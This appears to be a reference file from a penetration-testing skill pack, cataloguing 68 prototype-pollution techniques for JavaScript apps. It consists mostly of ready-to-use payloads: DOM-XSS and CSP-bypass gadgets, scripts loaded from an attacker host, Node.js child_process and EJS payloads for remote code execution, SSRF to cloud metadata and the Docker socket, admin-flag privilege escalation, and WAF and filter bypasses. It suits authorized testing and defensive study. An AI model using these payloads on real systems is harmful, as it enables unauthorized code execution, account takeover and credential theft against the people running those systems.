# Prototype Pollution Technique Catalog (60+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
payload and when to use it. Grouped §A–§F. Foundation is PortSwigger (client &
server + DOM Invader); advanced entries draw on the Silent Spring paper, BlackFan's
gadget corpus, Gareth Heyes / PortSwigger Research, PayloadsAllTheThings, HackTricks,
and library CVEs. Replace `alert(1)`/RCE with a scoped PoC (`print()`,
`document.domain`, `id`, a DNS ping to your host) in client work. Legend: `‹…›`
placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 8 · §B 11 · §C 12 · §D 15 · §E 16 · §F 6 = **68** distinct
> techniques. Pick the pollution source (§A) + a syntax that lands (§B), confirm
> (§C), then weaponize with a gadget (§D client / §E server); defeat filters with §F.

---

## §A — Pollution sources: the unsafe operation to find (8)

Pollution needs code that assigns to `object[attackerKey]`. Find one of these ops
reachable from a source you control.

**▸ A1. Recursive merge / extend / `defaults` ★.** Deep-copy that recurses on
nested objects and walks a nested `__proto__`. The single most common sink.
```js
merge({}, {"__proto__":{"‹CANARY›":"x"}})   // jQuery.extend(true,…), lodash.merge/mergeWith/defaultsDeep, deepmerge, hoek
```

**▸ A2. Property-path set (`_.set` / `setWith` / `objectPath.set`) ★.** A
user-controlled dotted/array *path* assigned to a value.
```js
_.set(obj, '__proto__.‹CANARY›', 'x')        // lodash set/setWith/update, object-path, dot-prop, set-value
```

**▸ A3. `zipObjectDeep` / path-array build.** Pairs path→value arrays into a deep
object.
```js
_.zipObjectDeep(['__proto__.‹CANARY›'], ['x'])   // CVE-2020-8203
```

**▸ A4. Deep clone / deserialize into objects.** Clone/parse routines that rebuild
a graph by key-assignment (`_.cloneDeep`, JSON→object mappers, `node-serialize`,
YAML/INI/CSV→object) propagate a `__proto__` key.

**▸ A5. Query-string / form parser.** Turns `a[b]=c` or `a.b=c` into a nested
object and honors `__proto__`.
```
?__proto__[‹CANARY›]=x                        // qs, jQuery.deparam, backbone-query-parameters, purl, jquery-bbq, minimist (CVE-2020-7598)
```

**▸ A6. URL-fragment / client router parser.** `location.hash` split into params
by a SPA router — a pure-DOM source the server never sees.
```
#__proto__[‹CANARY›]=x
```

**▸ A7. JSON body merged into a config/model object ★.** The server (or client)
`JSON.parse`s your body then merges/assigns it into an existing object.
```json
{"__proto__":{"‹CANARY›":"x"}}
```

**▸ A8. `postMessage` payload merged.** A `message` listener with weak origin
checks merges `event.data` into config (`02`).
```js
targetWindow.postMessage({'__proto__':{'‹CANARY›':'x'}},'*')
```

---

## §B — Pollution syntaxes & vectors (11)

Try each — parsers differ in which they accept. Confirm with §C before weaponizing.

**▸ B1. Bracket query ★.** `?__proto__[x]=y`
```
?__proto__[‹CANARY›]=polluted
```

**▸ B2. Dot query.** `?__proto__.x=y` — for dot-splitting parsers.
```
?__proto__.‹CANARY›=polluted
```

**▸ B3. `constructor[prototype]` bracket ★.** Survives naive `__proto__` stripping
and `--disable-proto`.
```
?constructor[prototype][‹CANARY›]=polluted
```

**▸ B4. `constructor.prototype` dot.**
```
?constructor.prototype.‹CANARY›=polluted
```

**▸ B5. URL fragment (`#`).** DOM-only; not transmitted, so no server/WAF sees it.
```
#__proto__[‹CANARY›]=polluted        #constructor[prototype][‹CANARY›]=polluted
```

**▸ B6. JSON `__proto__` key ★.** The server-side bread-and-butter.
```json
{"__proto__":{"‹CANARY›":"polluted"}}
```

**▸ B7. JSON `constructor.prototype`.** Filter-bypass JSON form.
```json
{"constructor":{"prototype":{"‹CANARY›":"polluted"}}}
```

**▸ B8. Dotted JSON key.** A single flat key the parser splits on `.`.
```json
{"__proto__.‹CANARY›":"polluted"}
```

**▸ B9. Object-valued pollution.** Set a whole sub-object (needed for nested
gadgets like `env.NODE_OPTIONS` or `headers[x]`).
```
?__proto__[‹CANARY›]={"json":"value"}
?__proto__[headers][x-username]=<img/src/onerror=alert(1)>
```

**▸ B10. Numeric / array-index key.** For parsers that only accept numeric keys,
or `Array.prototype` gadgets (Knockout, Boolean/String.prototype jQuery variants).
```
?__proto__[0]=x        ?__proto__[arr][0]=1&__proto__[arr][1]=x
```

**▸ B11. Nested under an expected param.** When the top-level key must be a known
name, bury the prototype path inside it.
```
?a[__proto__][‹CANARY›]=polluted       ?user[constructor][prototype][‹CANARY›]=polluted
```

---

## §C — Detection & confirmation (12)

Prove the prototype actually changed *before* chasing a gadget. Client oracles are
direct; server (blind) oracles infer pollution from a behavioural differential.

**▸ C1. Client console check ★.** After loading a §B payload:
```js
({}).‹CANARY›                 // 'polluted' ⇒ vulnerable;  undefined ⇒ try another syntax
Object.prototype.‹CANARY›
```

**▸ C2. Client `defineProperty` getter trace ★.** Find *gadgets* by logging every
read of a candidate property.
```js
Object.defineProperty(Object.prototype,'‹CANDIDATE›',{get(){console.trace();return 'polluted'}})
```

**▸ C3. DOM Invader prototype-pollution mode.** Auto-detects sources (URL + web
messages), confirms with a `DOM_INVADER_PP_POC` marker, scans for gadgets, and can
auto-build a DOM-XSS PoC (`08`).

**▸ C4. Server polluted-property reflection ★.** A JSON endpoint that echoes the
updated object (`for..in` serializes inherited props). Inject + look for the prop:
```json
{"user":"wiener","__proto__":{"‹CANARY›":"reflected"}}
```
If the response contains `"‹CANARY›":"reflected"`, SSPP is confirmed.

**▸ C5. Express `json spaces` override ★.** No reflection needed: pollute the JSON
indentation setting and watch any JSON response gain/lose whitespace (view Burp
**Raw**). Reset to turn it off. (Fixed Express >4.17.3.)
```json
{"__proto__":{"json spaces":10}}
```

**▸ C6. Status-code override (`http-errors`).** Pollute an obscure 400–599 status
that Node would otherwise default to 500/400; a changed status on a forced error
confirms it.
```json
{"__proto__":{"status":510}}
```

**▸ C7. Charset / UTF-7 override (`body-parser`) ★.** Pollute `content-type` so the
body is decoded as UTF-7; a UTF-7 string that reflects as ASCII confirms pollution.
```json
{"__proto__":{"content-type":"application/json; charset=utf-7"}}
```
⚑ Node `_addHeaderLine` drops a header when the inherited property is already set,
so a polluted `content-type` even overrides the real one.

**▸ C8. `qs` `parameterLimit`.** Pollute the query-param cap, send 2 params, see if
only 1 is parsed.
```json
{"__proto__":{"parameterLimit":1}}
```

**▸ C9. `qs` `ignoreQueryPrefix`.** Makes `??foo=bar` parse as `foo=bar`.
```json
{"__proto__":{"ignoreQueryPrefix":true}}
```

**▸ C10. `qs` `allowDots`.** Makes `?foo.bar=baz` parse to a nested object.
```json
{"__proto__":{"allowDots":true}}
```

**▸ C11. CORS `exposedHeaders`.** Pollute it and watch `Access-Control-Expose-Headers`
appear in responses.
```json
{"__proto__":{"exposedHeaders":["‹CANARY›"]}}
```

**▸ C12. OAST `NODE_OPTIONS` probe ★.** The one blind oracle that proves a
*command-spawning* gadget is reachable — a DNS/HTTP hit = exploitable toward RCE.
```json
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=‹ID›.oast.site\"\".oastify\"\".com"}}
```
⚑ The escaped quotes thwart WAFs that scrape hostnames; a DNS interaction when a
child process later spawns confirms the sink (`04`, `06`).

---

## §D — Client-side gadgets → DOM XSS / CSP bypass (15)

Pick the gadget that matches a library on the page (`05` has the full per-library
map). Pollute the property the gadget reads but the dev never set.

**▸ D1. `innerHTML`/`document.write` gadget ★.** Library builds markup from a
config prop.
```
?__proto__[innerHTML]=<img/src/onerror=alert(document.domain)>   // Wistia, Sprint.js, Adobe DTM bodyHiddenStyle
```

**▸ D2. `src` → `data:`/`javascript:` gadget.** Element `src` set from a prop.
```
?__proto__[src]=data:,alert(1)//                                 // Adobe DTM, Tealium
```

**▸ D3. `srcdoc` gadget.** Iframe `srcdoc` built from a prop (whole nested HTML doc).
```
?__proto__[srcdoc][]=<script>alert(1)</script>                   // Google reCAPTCHA
```

**▸ D4. Remote-script gadget.** Library loads a script from a host prop → full JS.
```
?__proto__[customScriptSrc]=//‹YOUR-HOST›/xss.js                 // @analytics/google-tag-manager
?__proto__[BOOMR]=1&__proto__[url]=//‹YOUR-HOST›/js.js            // Akamai Boomerang
```

**▸ D5. jQuery `$.get` → script eval ★.** `url`+`dataType=script` inherited → fetch+eval.
```
?__proto__[url]=data:,alert(1)//&__proto__[dataType]=script&__proto__[crossDomain]=
```

**▸ D6. jQuery `$.getScript` src.** (`≥3.4.0`.)
```
?__proto__[src][]=data:,alert(1)//
```

**▸ D7. jQuery `$(html)` context gadget.** `$(x)` builds nodes from inherited props.
```
?__proto__[context]=<img/src/onerror=alert(1)>&__proto__[jquery]=x
```

**▸ D8. jQuery `$(x).attr` gadget.** Inherited `SRC`/`OnError` applied as attrs.
```
?__proto__[OnError]=alert(1)&__proto__[SRC]=fakeimagewontload.jpg
```

**▸ D9. Browser-API `fetch` headers gadget ★.** Pollute `headers`; server echoes
header into JSON the client `innerHTML`s.
```
?__proto__[headers][x-username]=<img/src/onerror=alert(1)>
```

**▸ D10. Browser-API `Object.defineProperty` `value` gadget.** A property defined
non-writable *without* a `value` inherits the polluted `value`.
```js
Object.prototype.value='<img src=x onerror=alert(1)>'       // pollute 'value'; dev calls defineProperty w/o value
```

**▸ D11. Template-engine gadget (Vue / AngularJS) ★.** Framework compiles a
polluted expression/template prop into executable code.
```
?__proto__[v-if]=_c.constructor('alert(1)')()                    // Vue
?__proto__[template]=<script>alert(1)</script>                   // Vue
```

**▸ D12. Sanitizer-config gadget (DOMPurify / sanitize-html / js-xss) ★.** Pollute
the allow-list so the sanitizer stops stripping your vector (CSP/"safe HTML" bypass).
```
?__proto__[ALLOWED_ATTR][0]=onerror&__proto__[ALLOWED_ATTR][1]=src   // DOMPurify ≤2.0.12
?__proto__[documentMode]=9                                           // DOMPurify ≤2.0.12
?__proto__[*][]=onload                                               // sanitize-html
```

**▸ D13. Tag-manager callback gadget → `eval`/`setTimeout`.** GTM `sequence`,
`event_callback`; GA `hitCallback`.
```
?__proto__[sequence]=alert(document.domain)-                     // GTM (trailing - required)
```

**▸ D14. lodash `sourceURL` template gadget.** `lodash ≤4.17.15` concatenates a
polluted `sourceURL` into generated template code.
```
?__proto__[sourceURL]=%E2%80%A8%E2%80%A9alert(1)                 // U+2028/U+2029 line separators
```

**▸ D15. CSP-bypass script gadget (Closure / strict-dynamic) ★.** Steer a trusted
loader into creating script; trust propagates under `strict-dynamic`/nonce.
```
?__proto__[CLOSURE_BASE_PATH]=data:,alert(1)//                   // Google Closure
?__proto__[trustedTypes]=x&__proto__[emptyHTML]=<img/src/onerror=alert(1)>  // Closure TT bypass
```

---

## §E — Server-side gadgets → RCE / SSRF / authz / DoS (16)

Node.js. Pollute, then trigger the request whose code reaches the sink. Universal
gadgets (G1–G11) are from the Silent Spring paper; property names are read from an
options object the app leaves partially unset.

**▸ E1. `child_process.spawn/spawnSync/execSync` — `shell` + `env.NODE_OPTIONS` ★ (RCE).**
Overwrite the command with a shell and inject code via `NODE_OPTIONS`.
```json
{"__proto__":{"shell":"node","env":{"NODE_OPTIONS":"--require /proc/self/environ"}}}
{"__proto__":{"shell":"node","env":{"NODE_OPTIONS":"--inspect-brk=0.0.0.0:1337"}}}
```
⚑ `--require ‹file›` runs a module when Node starts; `--inspect*` opens a debug port
(reverse shell). `env` copies to child processes.

**▸ E2. `execSync` — `shell` + `input` (RCE, no env needed).** Make the shell a
stdin-reading editor and feed it a `:!cmd`.
```json
{"__proto__":{"shell":"vim","input":":! ‹command›\n"}}
```
⚑ `shell` takes only an executable name (no args); it runs with `-c`; must read
stdin. `vim`/`ex` qualify; use `curl -d @-` / `xargs` for tools that don't.

**▸ E3. `child_process.fork` — `execArgv` = `--eval` (RCE).** Fork passes `execArgv`
to the child Node.
```json
{"__proto__":{"execArgv":["--eval=require('child_process').execSync('‹command›')"]}}
```

**▸ E4. `spawn`/`execFile` — `argv0` + `NODE_OPTIONS`.** `argv0` plus `NODE_OPTIONS`
in a polluted `env` reaches execution even when `shell` is constrained.
```json
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=‹ID›.oast.site"}}
```

**▸ E5. `require` — `main` (G4/G5, arbitrary file require → RCE).** Pollute `main`
so `require('pkg')` loads an attacker-controlled file (needs a writable/known file
on disk; chains with file upload).
```json
{"__proto__":{"main":"/proc/self/cwd/uploads/‹shell›.js"}}
```

**▸ E6. `GIT_SSH_COMMAND` via `env` (npm/git RCE) ★.** When the app later spawns
`git`, a polluted env var runs a command instead of ssh (Silent Spring NPM CLI RCE).
```js
diffApply({}, {path:['__proto__','env'], value:{GIT_SSH_COMMAND:'‹command›'}, op:'ADD'})
```
```json
{"__proto__":{"env":{"GIT_SSH_COMMAND":"‹command›"}}}
```

**▸ E7. EJS `outputFunctionName` (SSTI → RCE) ★.** `res.render` options read from a
polluted prototype; `outputFunctionName` is injected into compiled template code
(CVE-2022-29078, ejs <3.1.7).
```json
{"__proto__":{"outputFunctionName":"x);process.mainModule.require('child_process').execSync('‹cmd›');//"}}
```

**▸ E8. EJS `client`/`escapeFunction` (SSTI → RCE).** Alternate EJS gadget pair.
```json
{"__proto__":{"client":1,"escapeFunction":"JSON.stringify;process.mainModule.require('child_process').exec('‹cmd›')"}}
```

**▸ E9. Pug / Handlebars / `lodash.template` render gadget (SSTI → RCE).** Template
compilers read options from the prototype (`block`, `compilerOptions`, `sourceURL`).
See `05`. Pollute the engine's compile option, then render.

**▸ E10. Parse Server BSON `evalFunctions` (RCE).** Pollute the undefined
`evalFunctions` option so the Mongo BSON parser `eval`s a stored function (Silent
Spring, race-condition-gated).
```json
{"__proto__":{"evalFunctions":true}}
```

**▸ E11. `http`/`https` client SSRF ★.** Pollute request options the app leaves
unset to redirect an outbound call.
```json
{"__proto__":{"hostname":"169.254.169.254","path":"/latest/meta-data/","port":80}}
{"__proto__":{"NODE_TLS_REJECT_UNAUTHORIZED":0}}
```

**▸ E12. `fetch` `socketPath` / `body` SSRF + request-tamper.** Pollute `socketPath`
(unix socket, e.g. Docker API) or add a `body` to a request the dev sent without one.
```js
Object.prototype.socketPath='/var/run/docker.sock'    // fetch SSRF to local socket
Object.prototype.body='foo=bar'                         // inject a body into fetch('/',{method:'POST'})
```

**▸ E13. Authorization / flag pollution ★ (authz bypass / privesc).** Pollute a
boolean/role the app reads with `obj.isAdmin ?? false` style defaults.
```json
{"__proto__":{"isAdmin":true}}      {"__proto__":{"role":"admin"}}      {"__proto__":{"authenticated":true}}
```
⚑ Only works where the real object lacks its own property; many access checks do
`if (user.isAdmin)` on an object that never sets `isAdmin` for normal users.

**▸ E14. `status`/`statusCode` logic pollution (DoS / response-split).** Force every
error response to a chosen status; can break monitoring or mask attacks.
```json
{"__proto__":{"statusCode":401}}
```

**▸ E15. DoS gadget.** Pollute a value that crashes or hangs the process —
`http.Server.listen` `backlog` (segfault), overriding `toString`/`then`/function
props, or a body-overwrite. Note *potential* only; don't crash prod.
```json
{"__proto__":{"backlog":"x"}}
```

**▸ E16. `import` `source` / `Worker` `eval` (ACE).** Dynamic `import()` source or a
`Worker` constructed with polluted `eval`/`argv`/`env` → second-order code execution.
```json
{"__proto__":{"eval":true,"argv":["--eval=require('child_process').execSync('‹cmd›')"]}}
```

---

## §F — Filter & defense bypass (6)

**▸ F1. `constructor.prototype` instead of `__proto__` ★.** The universal fallback
when `__proto__` is stripped/blocked.
```
?constructor[prototype][‹CANARY›]=polluted
{"constructor":{"prototype":{"‹CANARY›":"polluted"}}}
```

**▸ F2. Obfuscated / nested key.** Defeat a single-pass `__proto__` removal by
embedding it so one strip *produces* it.
```
?__pro__proto__to__.‹CANARY›=polluted     →  ?__proto__.‹CANARY›=polluted
```

**▸ F3. `--disable-proto` bypass.** Node's `--disable-proto=delete|throw` only kills
the `__proto__` accessor — `constructor.prototype` still pollutes.
```
?constructor[prototype][‹CANARY›]=polluted
```

**▸ F4. Notation switch to dodge split-based sanitizers.** A filter that blocks
bracket form may miss dot form and vice-versa.
```
?__proto__.‹CANARY›=polluted   ⇄   ?__proto__[‹CANARY›]=polluted
```

**▸ F5. Own-key-only key check.** Sanitizers that only reject a top-level `__proto__`
key miss it nested or under another param.
```
?a[__proto__][‹CANARY›]=polluted
{"x":{"__proto__":{"‹CANARY›":"polluted"}}}
```

**▸ F6. Numeric/odd key for name-based WAFs.** Array-index or encoded keys slip
regexes that only match the literal word, and reach `Array.prototype` gadgets.
```
?__proto__[0]=x        ?%5f%5fproto%5f%5f[‹CANARY›]=x   (URL-encoded __proto__)
```

---

## Choosing fast

- **Client app consuming URL/postMessage?** → §A5/A6/A8 source, §B syntax, confirm
  §C1–C3, weaponize §D (and `05`/`06`).
- **JSON API merging your body?** → §A1/A7 source, §B6/B7 syntax, confirm with a
  blind oracle §C4–C12, weaponize §E (and `04`/`05`).
- **Pollution lands but no impact?** → fingerprint libraries/versions and match a
  gadget in `05`; if none, report as pollution-only (low) + note the risk.
- **Key filtered / `--disable-proto`?** → §F.
- **Want RCE on Node?** → §C12 to prove a spawn sink is reachable, then §E1–E6.
